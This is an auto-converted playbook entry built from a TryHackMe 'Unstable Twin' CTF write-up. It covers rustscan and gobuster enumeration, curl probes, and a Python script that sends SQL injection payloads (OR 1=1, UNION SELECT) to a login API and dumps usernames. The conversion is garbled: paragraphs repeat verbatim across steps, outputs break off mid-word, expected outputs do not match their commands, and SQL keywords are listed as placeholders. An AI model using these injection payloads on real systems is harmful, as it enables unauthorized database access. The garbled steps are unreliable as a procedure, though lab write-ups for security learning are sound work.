---
id: challenge-internal-server-error-f62e4f
name: Internal Server Error
description: Welcome to my another writeup! In this TryHackMe Unstable Twin room, you'll learn: SQL injection, basic steganography and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [internal server error, sql_injection, tryhackme, internal, server, error]
tools: [gobuster, curl, python, file, steghide, john]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-f23c547e9f78
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [dcode]
---
# Internal Server Error

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-f23c547e9f78.json` (`TECH-EB0B3BB197B6459F`)
**Source validation:** `imported`

## When to use

- Internal Server Error
- sql_injection
- TryHackMe

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 8.0 80 | nginx 1.14.1

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack ttl 63 OpenSSH 8.0 (protocol 2.0) | ssh-hostkey: | 3072 baa2408edec37bc7f7b37e0c1eec9fb8 (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDP/bNr/nN/6PCa1yFPjA11XH0aZeVg2OMFGyxF3iCBim97a/vA33LYCnDGh7jjSP+wEzu2Xh6

### 2. HTTP on Port 80

Adding a new host to /etc/hosts: Home page: HTTP status code 404 Not Found. Let's enumerate hidden directories and files via gobuster: /info: Hmm... The login API needs to be called with the username and password form fields fields. We also found a build number and server name. Then I send the same requst, the HTTP headers changed: So we can send a GET request to /info to change different API services (Vincent or Julias)? /get_image: No clue what is it. Armed with above information, we know that Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# echo "$RHOSTS unstabletwin.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 [...] /info (Status: 200) [Size: 148] /get_image (Status: 500) [Size: 291] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100 [...] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# curl -vv http://unstable

### 3. HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: Home page: HTTP status code 404 Not Found. Let's enumerate hidden directories and files via gobuster: /info: Hmm... The login API needs to be called with the username and password form fields fields. We also found a build number and server name. Then I send the same requst, the HTTP headers changed: So we can send a GET request to /info to change different API services (Vincent or Julias)? /get_image: No clue what is it. Armed with above information, we know that Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# curl -vv http://unstabletwin.thm/ * Trying {target_ip}:80... * Connected to unstabletwin.thm ({target_ip}) port 80 (#0) > GET / HTTP/1.1 > Host: unstabletwin.thm > User-Agent: curl/7.86.0 > Accept: */* > * Mark bundle as not supporting multiuse < HTTP/1.1 404 NOT FOUND < Server: nginx/1.14.1 < Date: Wed, 04 Jan 2023 02:21:57 GMT < Content-Type: text/html; charset=utf-8 < Content-Length: 0 < Connection: keep-alive < * Connec

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 [...] /info (Status: 200) [Size: 148] /get_image (Status: 500) [Size: 291] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100 [...] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# curl -vv http://unstable

### 4. HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: Home page: HTTP status code 404 Not Found. Let's enumerate hidden directories and files via gobuster: /info: Hmm... The login API needs to be called with the username and password form fields fields. We also found a build number and server name. Then I send the same requst, the HTTP headers changed: So we can send a GET request to /info to change different API services (Vincent or Julias)? /get_image: No clue what is it. Armed with above information, we know that Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# curl -vv http://unstabletwin.thm/info * Trying {target_ip}:80... * Connected to unstabletwin.thm ({target_ip}) port 80 (#0) > GET /info HTTP/1.1 > Host: unstabletwin.thm > User-Agent: curl/7.86.0 > Accept: */* > * Mark bundle as not supporting multiuse < HTTP/1.1 200 OK < Server: nginx/1.14.1 < Date: Wed, 04 Jan 2023 02:26:03 GMT < Content-Type: application/json < Content-Length: 160 < Connection: keep-alive < Build Number:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 [...] /info (Status: 200) [Size: 148] /get_image (Status: 500) [Size: 291] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100 [...] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# curl -vv http://unstable

### 5. Initial Foothold

Now, we can write a simple python script to test SQL injection: Found user: julias, linda, marnie, mary_ann, vincent Now, we can confirm the login API is vulnerable to SQL injection. Then, we can enumerate the database: Found 2 columns Both columns accpet string data type. Find which DBMS (Database Management System): DBMS information: SQLite version 3.26.0 Next, we can enumerate table names: (Payloads from PayloadAllTheThings) Found table name: users, sqlite_sequence, notes Enumerate column nam

```python
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def sendRequest(url, data, number):
 requestResult = requests.post(url + 'api/login', data=data)
 print(f'[*] Sending request number: {number + 1}')

 print(requestResult.text)

def main():
 url = 'http://unstabletwin.thm/'
 payload = """' OR 1=1-- -"""

 data = {
 'username': payload,
 'password': 'test'
 }

 for number in range(2):
 thread = Thread(target=sendRequest, args=(url, data, number))
 thread.start()
 sleep(0.1)

if __name__ == '__main__':
 main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# python3 sqli.py [*] Sending request number: 1 [ [ 2, "julias" ], [ 4, "linda" ], [ 5, "marnie" ], [ 1, "mary_ann" ], [ 3, "vincent" ] ] [*] Sending request number: 2 "The username or password passed are not correct." ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# python3 sqli.py [*] Sending request number: 1 "The username or password passed are not correct." [*] Sending request number: 2 [ [ null, null ] ] ... ┌──(root🌸siunam)-[~/ctf/thm

### 6. Initial Foothold (command 2)

Now, we can write a simple python script to test SQL injection: Found user: julias, linda, marnie, mary_ann, vincent Now, we can confirm the login API is vulnerable to SQL injection. Then, we can enumerate the database: Found 2 columns Both columns accpet string data type. Find which DBMS (Database Management System): DBMS information: SQLite version 3.26.0 Next, we can enumerate table names: (Payloads from PayloadAllTheThings) Found table name: users, sqlite_sequence, notes Enumerate column nam

```python
payload = """' UNION ALL SELECT NULL,NULL-- -"""
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# python3 sqli.py [*] Sending request number: 1 [ [ 2, "julias" ], [ 4, "linda" ], [ 5, "marnie" ], [ 1, "mary_ann" ], [ 3, "vincent" ] ] [*] Sending request number: 2 "The username or password passed are not correct." ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# python3 sqli.py [*] Sending request number: 1 "The username or password passed are not correct." [*] Sending request number: 2 [ [ null, null ] ] ... ┌──(root🌸siunam)-[~/ctf/thm

### 7. Initial Foothold (command 3)

Now, we can write a simple python script to test SQL injection: Found user: julias, linda, marnie, mary_ann, vincent Now, we can confirm the login API is vulnerable to SQL injection. Then, we can enumerate the database: Found 2 columns Both columns accpet string data type. Find which DBMS (Database Management System): DBMS information: SQLite version 3.26.0 Next, we can enumerate table names: (Payloads from PayloadAllTheThings) Found table name: users, sqlite_sequence, notes Enumerate column nam

```python
payload = """' UNION ALL SELECT 'string1','string2'-- -"""
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# python3 sqli.py [*] Sending request number: 1 [ [ 2, "julias" ], [ 4, "linda" ], [ 5, "marnie" ], [ 1, "mary_ann" ], [ 3, "vincent" ] ] [*] Sending request number: 2 "The username or password passed are not correct." ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin] └─# python3 sqli.py [*] Sending request number: 1 "The username or password passed are not correct." [*] Sending request number: 2 [ [ null, null ] ] ... ┌──(root🌸siunam)-[~/ctf/thm

## Placeholders to review

`UNION`, `ALL`, `SELECT`, `NULL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
